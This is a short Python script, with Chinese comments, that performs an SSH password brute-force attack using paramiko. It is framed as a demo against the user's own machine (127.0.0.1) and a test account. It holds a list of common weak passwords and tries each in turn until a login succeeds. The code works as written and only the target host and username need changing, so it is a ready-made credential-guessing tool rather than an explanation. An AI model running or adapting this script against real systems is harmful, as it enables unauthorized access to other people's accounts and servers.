"""
ssh_brute_demo.py
功能 11 最小 SSH 暴破 demo
目标：127.0.0.1（你自己电脑的 OpenSSH Server）
依赖：paramiko  （python -m pip install paramiko）
"""
import paramiko
import sys
import time

# ============ 配置区（你按需改） ============
TARGET   = "127.0.0.1"      # 目标主机
PORT     = 22               # SSH 端口
USERNAME = "testuser"       # ← 改成你电脑的测试账号
TIMEOUT  = 3                # 单次连接超时（秒）

# 最小弱密码字典（演示用，真实字典可加载文件）
PASSWORDS = [
    "123456", "password", "12345678", "admin", "root",
    "test", "guest", "letmein", "qwerty", "abc123",
    "111111", "iloveyou", "welcome", "monkey", "dragon",
    "passw0rd", "1234", "12345", "123456789", "1234567",
    "test123", "Test1234",            # 大小写混合变体
    "P@ssw0rd", "qaz123", "1q2w3e4r",  # 常见变体
]

# ==========================================
def banner():
    print("=" * 56)
    print("  SSH 暴破 demo · 目标 = {}:{}".format(TARGET, PORT))
    print("  账号 = {}".format(USERNAME))
    print("  字典 = {} 条弱密码".format(len(PASSWORDS)))
    print("=" * 56)

def try_one(password: str):
    """试一条密码，返回 (ok, info)"""
    client = paramiko.SSHClient()
    try:
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(TARGET, PORT,
                        username=USERNAME, password=password,
                        timeout=TIMEOUT, allow_agent=False, look_for_keys=False)
        return True, "登录成功"
    except paramiko.AuthenticationException:
        return False, "认证失败"
    except paramiko.SSHException as e:
        return None, "SSH 异常: {}".format(e)
    except Exception as e:
        return None, "网络/超时: {}: {}".format(type(e).__name__, e)
    finally:
        try:
            client.close()
        except Exception:
            pass

def main():
    banner()
    t0 = time.time()
    found = None
    for i, pwd in enumerate(PASSWORDS, 1):
        ok, info = try_one(pwd)
        mark = {True: "✓ 命中", False: "✗ 错  ", None: "! 出错"}[ok]
        print("  [{:2d}/{:2d}] {:>8s}  密码={!r:20s}  {}".format(
            i, len(PASSWORDS), mark, pwd, info))
        if ok is True:
            found = pwd
            break
    dt = time.time() - t0
    print("-" * 56)
    if found:
        print("  ✓ 找到密码: {!r}   (耗时 {:.1f}s)".format(found, dt))
    else:
        print("  × 字典里没匹配项   (耗时 {:.1f}s)".format(dt))
    print("=" * 56)

if __name__ == "__main__":
    main()
